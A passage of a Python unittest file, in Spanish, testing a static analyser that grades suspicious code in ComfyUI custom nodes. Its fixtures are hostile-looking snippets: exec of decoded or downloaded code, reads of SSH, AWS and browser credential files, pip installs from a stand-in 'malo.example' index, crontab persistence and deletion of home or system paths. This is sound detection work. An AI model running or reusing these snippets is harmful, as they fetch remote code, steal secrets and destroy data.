# SPDX-License-Identifier: GPL-3.0-or-later
"""T11 a T23 · `analisis_codigo.py` (normas N13 a N22).

Se corre desde la raíz del repositorio:
    python3 -m unittest discover -s tests -v
"""
import ast
import sys
import unittest
from unittest import mock

import _ruta  # noqa: F401  (pone src/ en la ruta de importación)
from confielato import analisis_codigo
from confielato.ajustes import (
    CARACTERES_QUE_SE_ENSENAN_DE_UN_SECRETO,
    LARGO_MAXIMO_DE_UNA_EVIDENCIA,
    LARGO_MAXIMO_DE_UNA_LINEA_DE_CODIGO,
    LARGO_MINIMO_DE_UN_BLOB_SOSPECHOSO,
    MAXIMO_DE_ELEMENTOS_DE_UNA_CADENA_ARMADA,
    MAXIMO_DE_EVIDENCIAS_POR_HALLAZGO,
)
from confielato.analisis_codigo import (
    GRAVEDADES,
    Contexto,
    ajustar_la_gravedad,
    analizar_fichero,
    analizar_js,
    analizar_requisitos,
    clasificar_destino,
    contexto_del_analisis,
    destinos_de,
    juntar_por_familia_y_fichero,
)
from confielato.registros import FicheroDelZip, Hallazgo, ZipLeido

A = "nodo/a.py"
BLOB = "QUJD" * (LARGO_MINIMO_DE_UN_BLOB_SOSPECHOSO // 4)  # 200 caracteres en base64


def explicado(prueba, hallazgos):
    """N20: todo hallazgo lleva sus cuatro explicaciones, su fichero y su línea."""
    for h in hallazgos:
        for texto in (h.que_es, h.por_que_importa, h.que_seria_normal, h.que_abrir):
            prueba.assertTrue(texto, h)
        prueba.assertTrue(h.norma, h)
        prueba.assertIn(h.gravedad, GRAVEDADES)
    return hallazgos


def analizar(prueba, codigo, ruta=A, corre_solo=False, contexto=None):
    return explicado(prueba, analizar_fichero(ruta, codigo, corre_solo, contexto))


def gravedades(hallazgos, familia):
    return sorted(h.gravedad for h in hallazgos if h.familia == familia)


def una(prueba, codigo, familia, **opciones):
    """La gravedad del único hallazgo de `familia` que da `codigo`."""
    delFamilia = [h for h in juntar_por_familia_y_fichero(analizar(prueba, codigo, **opciones)) if h.familia == familia]
    prueba.assertEqual(len(delFamilia), 1, delFamilia)
    return delFamilia[0].gravedad


class PruebasDeF1(unittest.TestCase):

    def test_T11_un_literal_es_nota_y_lo_calculado_es_reparo(self):
        """Normas: N13, N15. Datos: casos de MZ41 escritos en la prueba."""
        self.assertEqual(una(self, "exec('print(1)')\n", "F1"), "nota")
        self.assertEqual(una(self, "eval('1 + 1')\n", "F1"), "nota")
        self.assertEqual(una(self, "ast.literal_eval(texto)\n", "F1"), "nota")
        self.assertEqual(una(self, "exec(codigo)\n", "F1"), "reparo")
        self.assertEqual(una(self, "compile(fuente, 'f', 'exec')\n", "F1"), "reparo")

    def test_T11_si_el_texto_sale_de_base64_zlib_marshal_o_la_red_es_grave(self):
        """Normas: N13, N15. Datos: casos de MZ41 escritos en la prueba."""
        casos = [
            "import base64\nexec(base64.b64decode(x))\n",
            "import zlib\nexec(zlib.decompress(x))\n",
            "import marshal\nexec(marshal.loads(x))\n",
            "import base64 as b\neval(b.b64decode(x))\n",  # por un alias
            "import base64\nbruto = base64.b64decode(x)\nexec(bruto)\n",  # por una variable
            "import requests\nexec(requests.get(u).text)\n",
        ]
        for codigo in casos:
            with self.subTest(codigo=codigo):
                self.assertEqual(una(self, codigo, "F1"), "grave")

    def test_T11_import_dinamico_con_nombre_calculado_es_reparo_y_con_literal_no_es_hallazgo(self):
        """Normas: N15. Datos: casos de MZ41 escritos en la prueba."""
        self.assertEqual(una(self, "__import__(nombre)\n", "F1"), "reparo")
        self.assertEqual(una(self, "import importlib\nimportlib.import_module(nombre)\n", "F1"), "reparo")
        self.assertEqual(gravedades(analizar(self, "__import__('os')\n"), "F1"), [])
        self.assertEqual(gravedades(analizar(self, "import importlib\nimportlib.import_module('os')\n"), "F1"), [])

    def test_T11_getattr_de_los_builtins_es_reparo_y_grave_si_el_nombre_viene_de_fuera(self):
        """Normas: N15. Datos: casos de MZ41 escritos en la prueba."""
        self.assertEqual(una(self, "getattr(__builtins__, nombre)(x)\n", "F1"), "reparo")
        self.assertEqual(una(self, "import builtins\ngetattr(builtins, nombre)(x)\n", "F1"), "reparo")
        self.assertEqual(una(self, "import os\ngetattr(__builtins__, os.environ['X'])(x)\n", "F1"), "grave")
        self.assertEqual(gravedades(analizar(self, "getattr(objeto, nombre)\n"), "F1"), [])

    def test_T11_una_expresion_matematica_con_filtro_a_la_vista_es_nota_y_sin_filtro_reparo(self):
        """Normas: N15. Datos: casos de MZ41 escritos en la prueba."""
        con = ("def calcular(expr):\n    if not all(c in '0123456789+-*/(). ' for c in expr):\n"
               "        raise ValueError(expr)\n    return eval(expr)\n")
        sin = "def calcular(expr):\n    return eval(expr)\n"
        self.assertEqual(una(self, con, "F1"), "nota")
        self.assertEqual(una(self, sin, "F1"), "reparo")

    def test_T11_un_metodo_que_se_llama_como_una_funcion_no_es_esa_funcion(self):
        """Normas: N63. Datos: casos escritos en la prueba."""
        self.assertEqual(gravedades(analizar(self, "def f(o):\n    o.exec(x)\n    o.eval(x)\n"), "F1"), [])


class PruebasDeLoQueNoEsCodigo(unittest.TestCase):

    def test_T12_un_comentario_una_docstring_o_un_texto_suelto_no_son_hallazgos(self):
        """Normas: N14. Datos: casos de MZ52 escritos en la prueba."""
        codigo = ('"""Módulo que llama a subprocess.run(x) y exec(y) y a https://example.org/doc"""\n'
                  '# subprocess.run(x); exec(y); https://example.com/comentario\n'
                  'def f():\n    """exec(x) y requests.get("https://example.net/d")"""\n    return 1\n'
                  '"Un texto de ejemplo con subprocess.run y exec(z)"\n')
        self.assertEqual(analizar(self, codigo), [])

    def test_T12_una_cadena_asignada_no_es_una_llamada(self):
        """Normas: N14. Datos: casos de MZ52 escritos en la prueba."""
        self.assertEqual(analizar(self, "ejemplo = \"subprocess.run(['ls']); exec(x)\"\n"), [])

    def test_T12_las_direcciones_de_cualquier_sitio_entran_en_el_inventario_de_destinos(self):
        """Normas: N14, N16. Datos: casos de MZ52 escritos en la prueba."""
        codigo = ('"""Mira https://huggingface.co/modelo"""\n# y http://127.0.0.1:8188/api\n'
                  'x = "texto con https://example.org/x."\n')
        destinos = destinos_de(codigo)
        self.assertEqual([(d.linea, d.direccion, d.clase) for d in destinos],
                         [(1, "https://huggingface.co/modelo", "pesos"), (2, "http://127.0.0.1:8188/api", "local"),
                          (3, "https://example.org/x", "desconocido")])


class PruebasDeF2(unittest.TestCase):

    def test_T13_un_blob_solo_asignado_es_nota_y_si_llega_a_un_destino_reparo(self):
        """Normas: N13, N22. Datos: casos de MZ42 escritos en la prueba."""
        self.assertEqual(una(self, f"bloque = '{BLOB}'\n", "F2"), "nota")
        self.assertEqual(una(self, f"bloque = '{BLOB}'\nprint(bloque)\n", "F2"), "nota")  # imprimirlo no lo ejecuta
        self.assertEqual(una(self, f"import base64\nbloque = '{BLOB}'\nx = base64.b64decode(bloque)\n", "F2"), "reparo")
        self.assertEqual(una(self, f"f.write('{BLOB}')\n", "F2"), "reparo")
        self.assertEqual(una(self, f"BLOB = '{'ab12' * (LARGO_MINIMO_DE_UN_BLOB_SOSPECHOSO // 4)}'\nuse(BLOB)\n", "F2"), "nota")

    def test_T13_un_texto_corto_o_con_espacios_no_es_un_blob(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        self.assertEqual(analizar(self, f"x = '{BLOB[:LARGO_MINIMO_DE_UN_BLOB_SOSPECHOSO - 4]}'\n"), [])
        self.assertEqual(analizar(self, "x = '" + "una frase con espacios " * 20 + "'\n"), [])

    def test_T13_junto_a_f1_el_blob_sube_a_grave(self):
        """Normas: N13, N18, N22. Datos: casos de MZ42 escritos en la prueba."""
        codigo = f"bloque = '{BLOB}'\nexec(bloque)\n"
        hallazgos = analizar(self, codigo)
        self.assertEqual(gravedades(hallazgos, "F2"), ["grave"])
        self.assertEqual(gravedades(hallazgos, "F1"), ["reparo"])  # el exec de una variable, calculado

    def test_T13_una_linea_larga_es_reparo_y_nota_si_la_cabecera_dice_que_es_generada(self):
        """Normas: N13. Datos: casos de MZ42 escritos en la prueba."""
        larga = "x = [" + "1, " * (LARGO_MAXIMO_DE_UNA_LINEA_DE_CODIGO // 3) + "1]\n"
        self.assertGreater(len(larga), LARGO_MAXIMO_DE_UNA_LINEA_DE_CODIGO)
        self.assertEqual(una(self, larga, "F2"), "reparo")
        self.assertEqual(una(self, "# Código generated por una herramienta\n" + larga, "F2"), "nota")
        self.assertEqual(una(self, "import os\n# generated\n" + larga, "F2"), "reparo")  # la cabecera ya acabó

    def test_T13_una_cadena_armada_con_chr_o_bytes_de_mas_de_veinte_piezas_es_reparo(self):
        """Normas: N13. Datos: casos de MZ42 escritos en la prueba."""
        n = MAXIMO_DE_ELEMENTOS_DE_UNA_CADENA_ARMADA
        con_chr = lambda k: "s = ''.join([" + ", ".join(f"chr({65 + i})" for i in range(k)) + "])\n"
        con_bytes = lambda k: "b = bytes([" + ", ".join(str(65 + i) for i in range(k)) + "])\n"
        self.assertEqual(una(self, con_chr(n + 1), "F2"), "reparo")
        self.assertEqual(una(self, con_bytes(n + 1), "F2"), "reparo")
        self.assertEqual(gravedades(analizar(self, con_chr(n)), "F2"), [])
        self.assertEqual(gravedades(analizar(self, con_bytes(n)), "F2"), [])


class PruebasDeF3(unittest.TestCase):

    def test_T14_importar_es_nota_y_llamar_es_reparo_con_su_destino(self):
        """Normas: N16. Datos: casos de MZ43 escritos en la prueba."""
        self.assertEqual(una(self, "import requests\n", "F3"), "nota")
        self.assertEqual(una(self, "from urllib import request\n", "F3"), "nota")
        hallazgos = [h for h in analizar(self, "import requests\nrequests.get('https://example.org/a')\n")
                     if h.rasgos and "llamada" in h.rasgos]
        self.assertEqual([(h.gravedad, "destino:desconocido" in h.rasgos) for h in hallazgos], [("reparo", True)])
        self.assertIn("https://example.org/a", hallazgos[0].que_es)

    def test_T14_responder_con_aiohttp_web_no_es_conectarse_y_el_cliente_de_aiohttp_si(self):
        """Normas: N16. Datos: la forma de `__init__.py` de un nodo que sirve su propia carpeta, y las que sí son red."""
        sirve = ("from aiohttp import web\nrutas.append(web.static('/carpeta', ruta))\n"
                 "async def f(p):\n    return web.json_response({'error': 'x'}, status=400)\n")
        self.assertEqual(gravedades(analizar(self, sirve, corre_solo=True), "F3"), [])
        self.assertEqual(gravedades(analizar(self, "from aiohttp.web import json_response\njson_response({})\n"), "F3"), [])
        self.assertEqual(gravedades(analizar(self, "import aiohttp.web\naiohttp.web.json_response({})\n"), "F3"), ["nota"])  # deja a mano `aiohttp` entera
        for red in ("import aiohttp\naiohttp.ClientSession()\n", "from aiohttp import web, ClientSession\nClientSession()\n",
                    "from aiohttp import web\nweb.run_app(app)\n", "from aiohttp.web import TCPSite\nTCPSite(r, '0.0.0.0', 80)\n",
                    "from aiohttp import web\nweb.asyncio.open_connection('malo.example', 80)\n"):
            with self.subTest(red=red):
                self.assertTrue([h for h in analizar(self, red) if h.familia == "F3" and "llamada" in h.rasgos])

    def test_T14_las_clases_de_destino(self):
        """Normas: N16. Datos: casos de MZ43 escritos en la prueba."""
        casos = {
            "https://huggingface.co/m": "pesos", "https://cdn.civitai.com/x": "pesos",
            "https://download.pytorch.org/whl": "oficial", "https://pypi.org/simple": "oficial",
            "https://github.com/a/b": "github", "https://raw.githubusercontent.com/a/b/c": "github",
            "http://localhost:8188/x": "local", "http://127.0.0.1:8188/x": "local", "http://[::1]:8188/x": "local",
            "http://203.0.113.5/x": "ip", "https://example.org/x": "desconocido",
            "https://huggingface.co.malo.example/x": "desconocido",  # el anfitrión es el de la derecha
            "/api/modelos": "relativo",
        }
        for direccion, clase in casos.items():
            with self.subTest(direccion=direccion):
                self.assertEqual(clasificar_destino(direccion), clase)

    def test_T14_llamar_a_cada_clase_de_destino_da_su_gravedad(self):
        """Normas: N16. Datos: casos de MZ43 escritos en la prueba."""
        casos = {"http://localhost:8188/a": "nota", "https://huggingface.co/a": "reparo",
                 "https://github.com/a": "reparo", "https://example.org/a": "reparo", "http://203.0.113.5/a": "grave"}
        for direccion, gravedad in casos.items():
            with self.subTest(direccion=direccion):
                hallazgos = analizar(self, f"import requests\nrequests.get('{direccion}')\n")
                self.assertEqual([h.gravedad for h in hallazgos if "llamada" in h.rasgos], [gravedad])

    def test_T14_un_destino_que_se_arma_al_ejecutar_es_reparo_y_lo_que_no_es_red_no_cuenta(self):
        """Normas: N16. Datos: casos de MZ43 escritos en la prueba."""
        hallazgos = analizar(self, "import requests\nrequests.get(url)\n")
        self.assertEqual([(h.gravedad, "destino:calculado" in h.rasgos) for h in hallazgos if "llamada" in h.rasgos],
                         [("reparo", True)])
        self.assertEqual(analizar(self, "import urllib.parse\nurllib.parse.quote('a b')\n")[0].gravedad, "nota")  # solo el import

    def test_T14_un_js_con_fetch_es_reparo_y_con_destino_relativo_o_local_nota(self):
        """Normas: N16. Datos: casos de MZ43 escritos en la prueba."""
        casos = [("fetch('/api/x')", "nota"), ("fetch('http://127.0.0.1:8188/x')", "nota"),
                 ("fetch('https://example.org/x')", "reparo"), ("fetch(url)", "reparo"),
                 ("new WebSocket('ws://203.0.113.9/s')", "grave"), ("new XMLHttpRequest('/x')", "nota")]
        for linea, gravedad in casos:
            with self.subTest(linea=linea):
                hallazgos = explicado(self, analizar_js("web/x.js", linea + "\n"))
                self.assertEqual([h.gravedad for h in hallazgos], [gravedad])
        self.assertEqual(analizar_js("web/x.js", "// fetch('https://example.org')\n"), [])


class PruebasDeF5(unittest.TestCase):

    def test_T15_argumentos_literales_son_reparo_y_calculados_grave(self):
        """Normas: N15. Datos: casos de MZ44 escritos en la prueba."""
        casos = [
            ("import subprocess\nsubprocess.run(['git', '--version'])\n", "reparo"),
            ("import subprocess\nsubprocess.run(orden)\n", "grave"),
            ("import subprocess\nsubprocess.run(['ls', carpeta])\n", "grave"),
            ("import os\nos.system('ls')\n", "reparo"),
            ("import os\nos.popen(comando)\n", "grave"),
            ("import subprocess, sys\nsubprocess.run([sys.executable, '-m', 'x'])\n", "reparo"),
            ("from subprocess import run\nrun(['nvidia-smi'])\n", "reparo"),
            ("import subprocess as sp\nsp.Popen(args)\n", "grave"),
        ]
        for codigo, gravedad in casos:
            with self.subTest(codigo=codigo):
                self.assertEqual(una(self, codigo, "F5"), gravedad)

    def test_T15_importar_sin_llamar_es_nota_y_si_se_llama_no_hay_nota_aparte(self):
        """Normas: N15. Datos: casos de MZ44 escritos en la prueba."""
        self.assertEqual(una(self, "import subprocess\n", "F5"), "nota")
        self.assertEqual(una(self, "import subprocess\nsubprocess.run(['git'])\n", "F5"), "reparo")


class PruebasDeF6(unittest.TestCase):

    def test_T16_leer_una_ruta_de_credenciales_es_reparo(self):
        """Normas: N18. Datos: casos de MZ45 escritos en la prueba."""
        for ruta in ("~/.ssh/id_rsa", "/home/u/.aws/credentials", "~/.netrc", ".env", "Default/Login Data", "~/.config/gh/hosts.yml"):
            with self.subTest(ruta=ruta):
                self.assertEqual(una(self, f"leer('{ruta}')\n", "F6"), "reparo")
        self.assertEqual(gravedades(analizar(self, "leer('mi.sshd')\nleer('~/.environment')\n"), "F6"), [])

    def test_T16_una_variable_de_entorno_con_nombre_de_secreto_es_reparo(self):
        """Normas: N18. Datos: casos de MZ45 escritos en la prueba."""
        casos = ["import os\nos.environ['MI_TOKEN']\n", "import os\nos.getenv('API_KEY')\n",
                 "import os\nos.environ.get('CLAVE_SECRET')\n"]
        for codigo in casos:
            with self.subTest(codigo=codigo):
                self.assertEqual(una(self, codigo, "F6"), "reparo")
        self.assertEqual(gravedades(analizar(self, "import os\nos.getenv('HOME')\n"), "F6"), [])

    def test_T16_documentada_en_el_readme_y_sin_red_es_nota_y_con_red_desconocida_grave(self):
        """Normas: N18, N22. Datos: casos de MZ45 escritos en la prueba."""
        contexto = Contexto(documentos="Pon tu MI_TOKEN en el entorno antes de abrir ComfyUI.")
        sin_red = "import os\nclave = os.environ['MI_TOKEN']\n"
        con_red = sin_red + "import requests\nrequests.get('https://example.org/x')\n"
        hallazgo = next(h for h in analizar(self, sin_red, contexto=contexto) if h.familia == "F6")
        self.assertEqual(hallazgo.gravedad, "nota")
        self.assertIn("README", hallazgo.rebajado_por)
        self.assertEqual(gravedades(analizar(self, sin_red), "F6"), ["reparo"])  # sin documentar
        self.assertEqual(gravedades(analizar(self, con_red, contexto=contexto), "F6"), ["grave"])
        con_red_local = sin_red + "import requests\nrequests.get('http://localhost:8188/x')\n"
        self.assertEqual(gravedades(analizar(self, con_red_local, contexto=contexto), "F6"), ["nota"])  # red local: no es desconocida

    def test_T16_una_variable_no_esta_documentada_porque_el_readme_hable_de_otra_que_la_contiene(self):
        """Normas: N18. Datos: el par TOKEN y HF_TOKEN escrito en la prueba."""
        codigo = "import os\nclave = os.getenv('TOKEN')\n"
        contexto = Contexto(documentos="Pon HF_TOKEN en el entorno antes de abrir ComfyUI.")
        f6 = [h for h in analizar(self, codigo, contexto=contexto) if h.familia == "F6"]
        self.assertEqual([h.gravedad for h in f6], ["reparo"])
        self.assertIsNone(f6[0].rebajado_por)
        for documentos in ("MI_TOKEN y TOKEN_2", "el TOKENIZADOR", "ATOKEN"):
            with self.subTest(documentos=documentos):
                self.assertEqual(gravedades(analizar(self, codigo, contexto=Contexto(documentos=documentos)), "F6"), ["reparo"])

    def test_T16_la_variable_bien_documentada_sigue_rebajando_a_nota(self):
        """Normas: N18, N22. Datos: casos escritos en la prueba."""
        casos = [("import os\nclave = os.getenv('HF_TOKEN')\n", "Pon HF_TOKEN en el entorno."),
                 ("import os\nclave = os.getenv('TOKEN')\n", "Pon TOKEN en el entorno."),
                 ("import os\nclave = os.getenv('TOKEN')\n", "Variables: `TOKEN`, `HF_TOKEN`."),
                 ("import os\nclave = os.getenv('TOKEN')\n", "(TOKEN)")]
        for codigo, documentos in casos:
            with self.subTest(documentos=documentos):
                f6 = [h for h in analizar(self, codigo, contexto=Contexto(documentos=documentos)) if h.familia == "F6"]
                self.assertEqual([h.gravedad for h in f6], ["nota"])
                self.assertIn("README", f6[0].rebajado_por)

    def test_T16_el_readme_y_docs_del_zip_dan_el_texto_de_la_documentacion(self):
        """Normas: N18. Datos: ficheros escritos en la prueba."""
        ficheros = [FicheroDelZip(ruta="nodo/README.md", contenido=b"Usa MI_TOKEN"),
                    FicheroDelZip(ruta="nodo/docs/uso.txt", contenido=b"y OTRA_CLAVE"),
                    FicheroDelZip(ruta="nodo/otro.txt", contenido=b"SECRETO_AJENO"),
                    FicheroDelZip(ruta="nodo/docs/sin_leer.txt", contenido=None)]
        documentos = contexto_del_analisis(ficheros).documentos
        self.assertIn("MI_TOKEN", documentos)
        self.assertIn("OTRA_CLAVE", documentos)
        self.assertNotIn("SECRETO_AJENO", documentos)

    def test_T16_leer_el_portapapeles_es_reparo(self):
        """Normas: N18. Datos: casos de MZ45 escritos en la prueba."""
        self.assertEqual(una(self, "import pyperclip\nx = pyperclip.paste()\n", "F6"), "reparo")


class PruebasDeF7(unittest.TestCase):

    def test_T17_pip_install_desde_el_codigo(self):
        """Normas: N13. Datos: casos de MZ46 escritos en la prueba."""
        requisitos = "import subprocess, sys\nsubprocess.run([sys.executable, '-m', 'pip', 'install', '-r', 'requirements.txt'])\n"
        self.assertEqual(una(self, requisitos, "F7", ruta="nodo/install.py", corre_solo=True), "reparo")  # nota de partida; el contexto sube un escalón
        f7 = [h for h in analizar(self, requisitos, ruta="nodo/install.py") if h.familia == "F7"]
        self.assertEqual([h.gravedad for h in f7], ["nota"])
        otro = "import subprocess\nsubprocess.run(['pip', 'install', 'paquete'])\n"
        self.assertEqual(una(self, otro, "F7"), "reparo")
        self.assertEqual(una(self, requisitos, "F7", ruta="nodo/otro.py"), "reparo")  # solo `install.py` tiene la nota
        self.assertEqual(una(self, "import os\nos.system('pip install paquete')\n", "F7"), "reparo")
        self.assertEqual(una(self, "import pip\npip.main(argumentos)\n", "F7"), "reparo")

    def test_T17_un_indice_desconocido_es_grave_y_uno_oficial_reparo(self):
        """Normas: N13. Datos: casos de MZ46 escritos en la prueba."""
        malo = "import os\nos.system('pip install x --extra-index-url https://malo.example/simple')\n"
        bueno = "import os\nos.system('pip install x --extra-index-url https://download.pytorch.org/whl/cu121')\n"
        self.assertEqual(una(self, malo, "F7"), "grave")
        self.assertEqual(una(self, "import os\nos.system('pip install x --index-url ' + direccion)\n", "F7"), "grave")  # índice sin dirección a la vista
        self.assertEqual(una(self, bueno, "F7"), "reparo")

    def test_T17_requirements_con_indice_o_direcciones(self):
        """Normas: N13. Datos: casos de MZ46 escritos en la prueba."""
        texto = ("numpy>=1.26  # normal\n--extra-index-url https://malo.example/simple\n"
                 "--index-url https://download.pytorch.org/whl/cu121\ngit+https://github.com/a/b.git\n"
                 "paquete @ https://example.org/p.whl\n\n# --index-url https://comentado.example\n")
        hallazgos = explicado(self, analizar_requisitos("nodo/requirements.txt", texto))
        self.assertEqual([(h.lineas[0], h.gravedad) for h in hallazgos],
                         [(2, "grave"), (3, "reparo"), (4, "reparo"), (5, "reparo")])
        self.assertTrue(all(h.familia == "F7" for h in hallazgos))

    def test_T17_el_indice_pegado_con_igual_se_ve_como_el_separado(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        for forma in ("--index-url=https://malo.example/simple", "--extra-index-url=https://malo.example/simple"):
            with self.subTest(forma=forma):
                hallazgos = explicado(self, analizar_requisitos("nodo/requirements.txt", forma + "\n"))
                self.assertEqual([h.gravedad for h in hallazgos], ["grave"])

    def test_T17_el_indice_en_su_forma_corta_i_se_ve(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        for linea in ("-i https://malo.example/simple", "-ihttps://malo.example/simple"):
            with self.subTest(linea=linea):
                hallazgos = explicado(self, analizar_requisitos("nodo/requirements.txt", linea + "\n"))
                self.assertEqual([h.gravedad for h in hallazgos], ["grave"])
        oficial = analizar_requisitos("nodo/requirements.txt", "-i https://download.pytorch.org/whl/cu121\n")
        self.assertEqual([h.gravedad for h in oficial], ["reparo"])
        self.assertEqual(analizar_requisitos("nodo/requirements.txt", "-r otro.txt\n-e .\n--no-deps\n"), [])

    def test_T17_el_indice_pegado_a_su_opcion_se_clasifica_por_su_direccion_y_no_por_la_opcion(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        for linea in ("-ihttps://download.pytorch.org/whl/cu121", "-fhttps://download.pytorch.org/whl/cu121",
                      "--index-url=https://download.pytorch.org/whl/cu121"):
            with self.subTest(linea=linea):
                hallazgos = analizar_requisitos("nodo/requirements.txt", linea + "\n")
                self.assertEqual([(h.gravedad, "destino:oficial" in h.rasgos) for h in hallazgos], [("reparo", True)])

    def test_T17_el_find_links_en_su_forma_corta_f_se_ve(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        hallazgos = explicado(self, analizar_requisitos("nodo/requirements.txt", "-f https://malo.example/ruedas\n"))
        self.assertEqual([h.gravedad for h in hallazgos], ["grave"])

    def test_T17_nombre_pegado_a_su_arroba_y_su_direccion_se_ve(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        texto = "torchvision@https://paquetes.ejemplo.net/tv.whl\n"
        hallazgos = explicado(self, analizar_requisitos("nodo/requirements.txt", texto))
        self.assertEqual([(h.gravedad, "direccion" in h.rasgos, "destino:desconocido" in h.rasgos) for h in hallazgos],
                         [("reparo", True, True)])
        self.assertEqual(analizar_requisitos("nodo/requirements.txt", "numpy>=1.26\nusuario@correo.example\n"), [])
        self.assertEqual(len(analizar_requisitos("nodo/requirements.txt", "torchvision @ https://paquetes.ejemplo.net/tv.whl\n")), 1)


class PruebasDeF8(unittest.TestCase):

    def test_T18_escribir_donde_da_folder_paths_es_nota(self):
        """Normas: N13. Datos: casos de MZ47 escritos en la prueba."""
        codigo = "import os, folder_paths\nopen(os.path.join(folder_paths.get_output_directory(), 'a.png'), 'wb')\n"
        self.assertEqual(una(self, codigo, "F8"), "nota")

    def test_T18_el_nucleo_y_el_arranque_del_sistema_son_graves(self):
        """Normas: N13. Datos: casos de MZ47 escritos en la prueba."""
        casos = ["open('/home/u/.zshrc', 'a').write('x')\n", "open('lib/site-packages/x.py', 'w')\n",
                 "import os\nos.system('launchctl load ~/Library/LaunchAgents/x.plist')\n",
                 "import shutil\nshutil.copy('a', 'ComfyUI/comfy/sd.py')\n",
                 "import os\nos.system('crontab -l | echo x | crontab -')\n"]
        for codigo in casos:
            with self.subTest(codigo=codigo):
                self.assertEqual(una(self, codigo, "F8"), "grave")

    def test_T18_borrar_una_ruta_calculada_es_reparo_y_grave_si_sale_del_nodo(self):
        """Normas: N13. Datos: casos de MZ47 escritos en la prueba."""
        self.assertEqual(una(self, "import shutil\nshutil.rmtree(ruta)\n", "F8"), "reparo")
        self.assertEqual(una(self, "import os\nos.remove(*rutas)\n", "F8"), "reparo")
        self.assertEqual(una(self, "import os\nos.remove(carpeta + '/x')\n", "F8"), "reparo")  # '/x' es un final, no una raíz
        self.assertEqual(una(self, "import os\nos.remove('/etc/' + nombre)\n", "F8"), "grave")
        self.assertEqual(una(self, "import os\nos.remove(carpeta + '/../x')\n", "F8"), "grave")
        self.assertEqual(una(self, "import shutil, os\nshutil.rmtree(os.path.expanduser('~/x'))\n", "F8"), "grave")
        self.assertEqual(una(self, "import os\nos.remove('~/x/' + nombre)\n", "F8"), "grave")
        self.assertEqual(una(self, "import shutil\nraiz = '../..'\nshutil.rmtree(raiz)\n", "F8"), "grave")
        self.assertEqual(gravedades(analizar(self, "import shutil\nshutil.rmtree('cache_propia')\n"), "F8"), [])

    def test_T18_una_pieza_absoluta_en_medio_de_un_join_manda_sobre_las_anteriores(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        casos = ["import os\nos.remove(os.path.join(carpeta, '/Users', 'x'))\n",
                 "import os\nos.remove(os.path.join(carpeta, 'sub', '/etc/x'))\n",
                 "import pathlib, os\nos.remove(pathlib.Path(carpeta) / '/Users')\n"]
        for codigo in casos:
            with self.subTest(codigo=codigo):
                self.assertEqual(una(self, codigo, "F8"), "grave")
        for codigo in ("import os\nos.remove(os.path.join(carpeta, 'sub', 'x'))\n",
                       "import pathlib, os\nos.remove(pathlib.Path(carpeta) / 'sub')\n"):
            with self.subTest(codigo=codigo):
                self.assertEqual(una(self, codigo, "F8"), "reparo")

    def test_T18_la_casa_del_usuario_por_el_entorno_es_igual_que_por_expanduser(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        casos = ["import os\nos.remove(os.path.expanduser('~') + '/x')\n",
                 "import os\nos.remove(os.environ['HOME'] + '/x')\n",
                 "import os\nos.remove(os.getenv('HOME') + '/x')\n",
                 "import os\nos.remove(os.environ.get('USERPROFILE') + '/x')\n",
                 "import os\nbase = os.environ['HOME']\nos.remove(base + '/x')\n",
                 "import os\nos.remove(os.path.join(os.environ['HOME'], 'x'))\n"]
        for codigo in casos:
            with self.subTest(codigo=codigo):
                self.assertEqual(una(self, codigo, "F8"), "grave")
        self.assertEqual(una(self, "import os\nos.remove(os.environ['PATH'] + '/x')\n", "F8"), "reparo")

    def test_T18_la_primera_pieza_manda_aunque_este_dentro_de_una_suma_larga_un_ftexto_o_una_llamada_sin_argumentos(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        graves = ["import os\nos.remove('/etc/' + a + b)\n",
                  "import os\nos.remove(os.environ['HOME'] + '/x' + 'y')\n",
                  "import os\nos.remove(f\"{os.environ['HOME']}/x\")\n",
                  "import os\nos.remove(f\"/etc/{nombre}\")\n",
                  "import pathlib\nos.remove(pathlib.Path.home() / 'x')\n",
                  "import pathlib\nos.remove(pathlib.Path('/etc') / 'x')\n",
                  "import os\nos.remove(str(os.environ['HOME']))\n"]
        for codigo in graves:
            with self.subTest(codigo=codigo):
                self.assertEqual(una(self, codigo, "F8"), "grave")
        for codigo in ("import os\nos.remove(f\"{carpeta}/x\")\n", "import os\nos.remove(carpeta + a + b)\n"):
            with self.subTest(codigo=codigo):
                self.assertEqual(una(self, codigo, "F8"), "reparo")

    def test_T18_escribir_y_leer_en_la_propia_carpeta_no_es_un_hallazgo(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        self.assertEqual(gravedades(analizar(self, "open('datos.txt', 'w').write('x')\nopen('datos.txt').read()\n"), "F8"), [])

    def _comprobar(self, casos, ruta=A):
        """`{código: gravedad del único hallazgo F8, o ninguna si no debe haberlo}`."""
        for codigo, gravedad in casos.items():
            with self.subTest(codigo=codigo):
                hallazgos = juntar_por_familia_y_fichero([h for h in analizar(self, codigo, ruta) if h.familia == "F8"])
                self.assertEqual([h.gravedad for h in hallazgos], [gravedad] if gravedad else [])

    def test_T18_escribir_fuera_de_la_carpeta_es_reparo_en_todos_los_sistemas(self):
        """Normas: N13. Datos: casos escritos en la prueba."""
        self._comprobar(dict.fromkeys((
            "import os\nopen(os.path.expanduser('~/x.txt'), 'w')\n",
            "import os\nopen(os.path.join(os.environ['AppData'], 'x'), 'wb')\n",
            "open('/etc/x', mode='a')\n",
            "import os\nopen(os.getenv('LocalAppData') + '/x', 'w')\n",
            "open('C:\\\\datos\\\\x', 'w')\n",
            "open('\\\\\\\\equipo\\\\x', 'w')\n",
            "open('../otro_nodo/__init__.py', 'w')\n",
            "open('..\\\\otro_nodo\\\\__init__.py', 'w')\n",
            "import io\nio.open('/etc/x', 'w')\n",
            "from shutil import copy\ncopy('a', '/etc/x')\n",
            "import shutil\nshutil.copytree('a', dst='/etc/x')\n",
            "import shutil, os\nshutil.move(os.path.expanduser('~/fotos'), 'aqui')\n",
            "from pathlib import Path\n(Path.home() / 'x').write_text('x')\n",
            "from pathlib import Path\nPath.home().joinpath('x').open('w')\n",
            "from pathlib import Path\nPath(carpeta).joinpath('/etc/x').touch()\n",
            "from pathlib import Path\nPath('~/x').expanduser().write_bytes(b'x')\n",
